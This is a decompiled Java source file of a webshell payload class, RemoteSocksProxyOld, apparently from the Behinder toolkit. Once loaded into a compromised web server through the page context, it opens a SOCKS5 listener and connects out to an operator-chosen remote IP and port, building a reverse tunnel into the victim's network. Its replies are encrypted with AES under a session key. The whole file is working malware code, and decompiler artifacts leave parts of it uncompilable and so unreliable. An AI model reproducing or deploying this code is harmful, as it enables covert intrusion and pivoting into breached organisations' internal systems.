/*
 * Decompiled with CFR 0.153-SNAPSHOT (d6f6758-dirty).
 */
package net.rebeyond.behinder.payload.java;

import java.io.DataInputStream;
import java.io.DataOutputStream;
import java.io.IOException;
import java.io.OutputStream;
import java.lang.reflect.Method;
import java.net.InetAddress;
import java.net.InetSocketAddress;
import java.net.ServerSocket;
import java.net.Socket;
import java.nio.ByteBuffer;
import java.nio.channels.SocketChannel;
import java.util.Enumeration;
import java.util.HashMap;
import java.util.Map;
import java.util.Random;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;

public class RemoteSocksProxyOld
implements Runnable {
    public static String action;
    public static String remoteIP;
    public static String remotePort;
    private Object Request;
    private Object Response;
    private Object Session;
    private int listenPort = 5555;
    private String threadType;
    private Map<String, Object> paramMap;

    public RemoteSocksProxyOld(String threadType, Map<String, Object> paramMap) {
        this.threadType = threadType;
        this.paramMap = paramMap;
    }

    public RemoteSocksProxyOld() {
    }

    /*
     * WARNING - Removed try catching itself - possible behaviour change.
     * Loose catch block
     */
    public boolean equals(Object obj) {
        block25: {
            HashMap<String, String> result;
            block24: {
                try {
                    this.fillContext(obj);
                } catch (Exception e) {
                    return true;
                }
                result = new HashMap<String, String>();
                HashMap<String, Object> paramMap = new HashMap<String, Object>();
                paramMap.put("remoteIP", remoteIP);
                paramMap.put("remotePort", remotePort);
                paramMap.put("request", this.Request);
                paramMap.put("response", this.Response);
                paramMap.put("session", this.Session);
                String socksServerHash = "socks_server_" + this.listenPort;
                paramMap.put("serverSocketHash", socksServerHash);
                if (action.equals("create")) {
                    try {
                        ServerSocket serverSocket = new ServerSocket(0, 50);
                        this.listenPort = serverSocket.getLocalPort();
                        paramMap.put("listenPort", this.listenPort);
                        this.sessionSetAttribute(this.Session, socksServerHash, serverSocket);
                        serverSocket.setReuseAddress(true);
                        new Thread(new RemoteSocksProxyOld("daemon", paramMap)).start();
                        Thread.sleep(500L);
                        new Thread(new RemoteSocksProxyOld("link", paramMap)).start();
                        result.put("status", "success");
                        result.put("msg", "success");
                    } catch (Exception e) {
                        result.put("status", "fail");
                        result.put("msg", e.getMessage());
                    }
                    break block24;
                }
                if (!action.equals("stop")) break block24;
                Enumeration keys2 = this.sessionGetAttributeNames(this.Session);
                while (keys2.hasMoreElements()) {
                    String key = keys2.nextElement().toString();
                    if (!key.startsWith("socks_")) continue;
                    Object socket = this.sessionGetAttribute(this.Session, key);
                    this.sessionRemoveAttribute(this.Session, key);
                    if (socket.getClass().getName().indexOf("SocketChannel") >= 0) {
                        try {
                            ((SocketChannel)socket).close();
                        } catch (IOException e) {}
                        continue;
                    }
                    if (socket.getClass().getName().indexOf("ServerSocket") >= 0) {
                        try {
                            ((ServerSocket)socket).close();
                        } catch (IOException e) {}
                        continue;
                    }
                    try {
                        ((Socket)socket).close();
                    } catch (IOException e) {}
                }
                result.put("status", "success");
                result.put("msg", "success");
            }
            try {
                Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                Method write = so.getClass().getMethod("write", byte[].class);
                write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
            } catch (Exception e) {
                e.printStackTrace();
            }
            break block25;
            catch (Exception e) {
                try {
                    result.put("status", "fail");
                    result.put("msg", e.getMessage());
                } catch (Throwable throwable) {
                    try {
                        Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                        Method write = so.getClass().getMethod("write", byte[].class);
                        write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                        so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                        so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                    } catch (Exception e2) {
                        e2.printStackTrace();
                    }
                    throw throwable;
                }
                try {
                    Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write = so.getClass().getMethod("write", byte[].class);
                    write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                    so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                    so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                } catch (Exception e3) {
                    e3.printStackTrace();
                }
            }
        }
        return true;
    }

    @Override
    public void run() {
        if (this.threadType.equals("daemon")) {
            Object session = this.paramMap.get("session");
            ServerSocket serverSocket = (ServerSocket)this.sessionGetAttribute(session, this.paramMap.get("serverSocketHash").toString());
            try {
                while (true) {
                    Socket serverInnersocket = serverSocket.accept();
                    String serverInnersocketHash = "socks_server_inner_" + serverInnersocket.getInetAddress().getHostAddress() + "_" + serverInnersocket.getPort();
                    this.paramMap.put("serverInnersocketHash", serverInnersocketHash);
                    this.sessionSetAttribute(session, serverInnersocketHash, serverInnersocket);
                    new Thread(new RemoteSocksProxyOld("session", this.paramMap)).start();
                }
            } catch (Exception e) {}
        } else if (this.threadType.equals("link")) {
            try {
                Object session = this.paramMap.get("session");
                String remoteIP = this.paramMap.get("remoteIP").toString();
                int remotePort = Integer.parseInt(this.paramMap.get("remotePort").toString());
                int listenPort = Integer.parseInt(this.paramMap.get("listenPort").toString());
                SocketChannel outerSocketChannel = SocketChannel.open();
                outerSocketChannel.connect(new InetSocketAddress(remoteIP, remotePort));
                String outerSocketChannelHash = "socks_outer_" + outerSocketChannel.socket().getLocalPort() + "_" + remoteIP + "_" + remotePort;
                this.sessionSetAttribute(session, outerSocketChannelHash, outerSocketChannel);
                this.paramMap.put("outerSocketChannelHash", outerSocketChannelHash);
                SocketChannel innerSocketChannel = SocketChannel.open();
                innerSocketChannel.connect(new InetSocketAddress("127.0.0.1", listenPort));
                String innerSocketChannelHash = "socks_inner_" + innerSocketChannel.socket().getLocalPort();
                this.sessionSetAttribute(session, innerSocketChannelHash, innerSocketChannel);
                this.paramMap.put("innerSocketChannelHash", innerSocketChannelHash);
                new Thread(new RemoteSocksProxyOld("linkRead", this.paramMap)).start();
                new Thread(new RemoteSocksProxyOld("linkWrite", this.paramMap)).start();
            } catch (IOException e) {
                e.printStackTrace();
            }
        } else {
            if (this.threadType.equals("linkRead")) {
                Object session = this.paramMap.get("session");
                SocketChannel outerSocketChannel = (SocketChannel)this.sessionGetAttribute(session, this.paramMap.get("outerSocketChannelHash").toString());
                SocketChannel innerSocketChannel = (SocketChannel)this.sessionGetAttribute(session, this.paramMap.get("innerSocketChannelHash").toString());
                while (true) {
                    try {
                        while (true) {
                            SocketChannel localSocketChannel = innerSocketChannel;
                            SocketChannel remoteSocketChannel = outerSocketChannel;
                            ByteBuffer buf = ByteBuffer.allocate(512);
                            int bytesRead = localSocketChannel.read(buf);
                            OutputStream so = remoteSocketChannel.socket().getOutputStream();
                            while (bytesRead > 0) {
                                so.write(buf.array(), 0, bytesRead);
                                so.flush();
                                buf.clear();
                                bytesRead = localSocketChannel.read(buf);
                            }
                            so.flush();
                            so.close();
                        }
                    } catch (IOException e) {
                        continue;
                    }
                    break;
                }
            }
            if (this.threadType.equals("linkWrite")) {
                Object session = this.paramMap.get("session");
                SocketChannel outerSocketChannel = (SocketChannel)this.sessionGetAttribute(session, this.paramMap.get("outerSocketChannelHash").toString());
                SocketChannel innerSocketChannel = (SocketChannel)this.sessionGetAttribute(session, this.paramMap.get("innerSocketChannelHash").toString());
                while (true) {
                    try {
                        while (true) {
                            SocketChannel localSocketChannel = innerSocketChannel;
                            SocketChannel remoteSocketChannel = outerSocketChannel;
                            ByteBuffer buf = ByteBuffer.allocate(512);
                            int bytesRead = remoteSocketChannel.read(buf);
                            OutputStream so = localSocketChannel.socket().getOutputStream();
                            while (bytesRead > 0) {
                                so.write(buf.array(), 0, bytesRead);
                                so.flush();
                                buf.clear();
                                bytesRead = remoteSocketChannel.read(buf);
                            }
                            so.flush();
                            so.close();
                        }
                    } catch (IOException e) {
                        continue;
                    }
                    break;
                }
            }
            if (this.threadType.equals("session")) {
                Object session = this.paramMap.get("session");
                Socket serverInnersocket = (Socket)this.sessionGetAttribute(session, this.paramMap.get("serverInnersocketHash").toString());
                try {
                    if (this.handleSocks(serverInnersocket)) {
                        Thread writer = new Thread(new RemoteSocksProxyOld("sessionWrite", this.paramMap));
                        writer.start();
                        Thread reader = new Thread(new RemoteSocksProxyOld("sessionRead", this.paramMap));
                        reader.start();
                        new Thread(new RemoteSocksProxyOld("link", this.paramMap)).start();
                    }
                } catch (Exception e) {
                    e.printStackTrace();
                }
            } else if (this.threadType.equals("sessionRead")) {
                Object session = this.paramMap.get("session");
                Socket serverInnersocket = (Socket)this.sessionGetAttribute(session, this.paramMap.get("serverInnersocketHash").toString());
                Socket targetSocket = (Socket)this.sessionGetAttribute(session, this.paramMap.get("targetSocketHash").toString());
                if (serverInnersocket != null) {
                    try {
                        byte[] buf = new byte[512];
                        int bytesRead = targetSocket.getInputStream().read(buf);
                        while (bytesRead > 0) {
                            serverInnersocket.getOutputStream().write(buf, 0, bytesRead);
                            serverInnersocket.getOutputStream().flush();
                            bytesRead = targetSocket.getInputStream().read(buf);
                        }
                    } catch (Exception e) {
                        e.printStackTrace();
                    }
                    try {
                        serverInnersocket.close();
                        targetSocket.close();
                    } catch (Exception e) {
                        e.printStackTrace();
                    }
                }
            } else if (this.threadType.equals("sessionWrite")) {
                Object session = this.paramMap.get("session");
                Socket serverInnersocket = (Socket)this.sessionGetAttribute(session, this.paramMap.get("serverInnersocketHash").toString());
                Socket targetSocket = (Socket)this.sessionGetAttribute(session, this.paramMap.get("targetSocketHash").toString());
                if (serverInnersocket != null) {
                    try {
                        byte[] buf = new byte[512];
                        int bytesRead = serverInnersocket.getInputStream().read(buf);
                        while (bytesRead > 0) {
                            targetSocket.getOutputStream().write(buf, 0, bytesRead);
                            targetSocket.getOutputStream().flush();
                            bytesRead = serverInnersocket.getInputStream().read(buf);
                        }
                    } catch (Exception e) {
                        e.printStackTrace();
                    }
                    try {
                        serverInnersocket.close();
                        targetSocket.close();
                    } catch (Exception e) {
                        e.printStackTrace();
                    }
                }
            }
        }
    }

    private boolean handleSocks(Socket socket) throws Exception {
        int ver = socket.getInputStream().read();
        if (ver == 5) {
            return this.parseSocks5(socket);
        }
        if (ver == 4) {
            return this.parseSocks4(socket);
        }
        return false;
    }

    private boolean parseSocks5(Socket socket) throws Exception {
        int atyp;
        int rsv;
        int cmd;
        DataInputStream ins = new DataInputStream(socket.getInputStream());
        DataOutputStream os = new DataOutputStream(socket.getOutputStream());
        int nmethods = ins.read();
        for (int i = 0; i < nmethods; ++i) {
            int n = ins.read();
        }
        os.write(new byte[]{5, 0});
        int version2 = ins.read();
        if (version2 == 2) {
            version2 = ins.read();
            cmd = ins.read();
            rsv = ins.read();
            atyp = ins.read();
        } else {
            cmd = ins.read();
            rsv = ins.read();
            atyp = ins.read();
        }
        byte[] targetPort = new byte[2];
        String host = "";
        if (atyp == 1) {
            byte[] target = new byte[4];
            ins.readFully(target);
            ins.readFully(targetPort);
            String[] tempArray = new String[4];
            for (int i = 0; i < target.length; ++i) {
                int temp = target[i] & 0xFF;
                tempArray[i] = temp + "";
            }
            for (String temp : tempArray) {
                host = host + temp + ".";
            }
            host = host.substring(0, host.length() - 1);
        } else if (atyp == 3) {
            int targetLen = ins.read();
            byte[] target = new byte[targetLen];
            ins.readFully(target);
            ins.readFully(targetPort);
            host = new String(target);
        } else if (atyp == 4) {
            byte[] target = new byte[16];
            ins.readFully(target);
            ins.readFully(targetPort);
            host = new String(target);
        }
        int port = (targetPort[0] & 0xFF) * 256 + (targetPort[1] & 0xFF);
        if (cmd == 2 || cmd == 3) {
            throw new Exception("not implemented");
        }
        if (cmd == 1) {
            host = InetAddress.getByName(host).getHostAddress();
            try {
                Socket targetSocket = new Socket(host, port);
                String targetSocketHash = "socks_target_" + targetSocket.getLocalPort() + "_" + host + "_" + port;
                this.paramMap.put("targetSocketHash", targetSocketHash);
                this.sessionSetAttribute(this.paramMap.get("session"), targetSocketHash, targetSocket);
                os.write(RemoteSocksProxyOld.mergeByteArray({5, 0, 0, 1}, InetAddress.getByName(host).getAddress(), targetPort));
                return true;
            } catch (Exception e) {
                os.write(RemoteSocksProxyOld.mergeByteArray({5, 5, 0, 1}, InetAddress.getByName(host).getAddress(), targetPort));
                throw new Exception(String.format("[%s:%d] Remote failed", host, port));
            }
        }
        throw new Exception("Socks5 - Unknown CMD");
    }

    private boolean parseSocks4(Socket socket) {
        return false;
    }

    public static byte[] mergeByteArray(byte[] ... byteArray) {
        int totalLength = 0;
        for (int i = 0; i < byteArray.length; ++i) {
            if (byteArray[i] == null) continue;
            totalLength += byteArray[i].length;
        }
        byte[] result = new byte[totalLength];
        int cur = 0;
        for (int i = 0; i < byteArray.length; ++i) {
            if (byteArray[i] == null) continue;
            System.arraycopy(byteArray[i], 0, result, cur, byteArray[i].length);
            cur += byteArray[i].length;
        }
        return result;
    }

    private void fillContext(Object obj) throws Exception {
        if (obj.getClass().getName().indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            Map objMap = (Map)obj;
            this.Session = objMap.get("session");
            this.Response = objMap.get("response");
            this.Request = objMap.get("request");
        }
        this.Response.getClass().getMethod("setCharacterEncoding", String.class).invoke(this.Response, "UTF-8");
    }

    private static String base64encode(String content) throws Exception {
        String result = "";
        String version2 = System.getProperty("java.version");
        if (version2.compareTo("1.9") >= 0) {
            Class<?> Base642 = Class.forName("java.util.Base64");
            Object Encoder2 = Base642.getMethod("getEncoder", null).invoke(Base642, null);
            result = (String)Encoder2.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder2, new Object[]{content.getBytes("UTF-8")});
        } else {
            Class<?> Base643 = Class.forName("sun.misc.BASE64Encoder");
            Object Encoder3 = Base643.newInstance();
            result = (String)Encoder3.getClass().getMethod("encode", byte[].class).invoke(Encoder3, new Object[]{content.getBytes("UTF-8")});
            result = result.replace("\n", "").replace("\r", "");
        }
        return result;
    }

    private String buildJson(Map<String, String> entity, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        String version2 = System.getProperty("java.version");
        sb.append("{");
        for (String key : entity.keySet()) {
            sb.append("\"" + key + "\":\"");
            String value = entity.get(key).toString();
            if (encode) {
                value = RemoteSocksProxyOld.base64encode(value);
            }
            sb.append(value);
            sb.append("\",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("}");
        return sb.toString();
    }

    private byte[] Encrypt(byte[] bs) throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        byte[] raw = key.getBytes("utf-8");
        SecretKeySpec skeySpec = new SecretKeySpec(raw, "AES");
        Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
        cipher.init(1, skeySpec);
        byte[] encrypted = cipher.doFinal(bs);
        return encrypted;
    }

    private Object sessionGetAttribute(Object session, String key) {
        Object result = null;
        try {
            result = session.getClass().getMethod("getAttribute", String.class).invoke(session, key);
        } catch (Exception exception) {
            // empty catch block
        }
        return result;
    }

    private void sessionSetAttribute(Object session, String key, Object value) {
        try {
            session.getClass().getMethod("setAttribute", String.class, Object.class).invoke(session, key, value);
        } catch (Exception exception) {
            // empty catch block
        }
    }

    private Enumeration sessionGetAttributeNames(Object session) {
        Enumeration result = null;
        try {
            result = (Enumeration)session.getClass().getMethod("getAttributeNames", new Class[0]).invoke(session, new Object[0]);
        } catch (Exception exception) {
            // empty catch block
        }
        return result;
    }

    private void sessionRemoveAttribute(Object session, String key) {
        try {
            session.getClass().getMethod("removeAttribute", new Class[0]).invoke(session, key);
        } catch (Exception exception) {
            // empty catch block
        }
    }

    private byte[] getMagic() throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        int magicNum = Integer.parseInt(key.substring(0, 2), 16) % 16;
        Random random = new Random();
        byte[] buf = new byte[magicNum];
        for (int i = 0; i < buf.length; ++i) {
            buf[i] = (byte)random.nextInt(256);
        }
        return buf;
    }
}

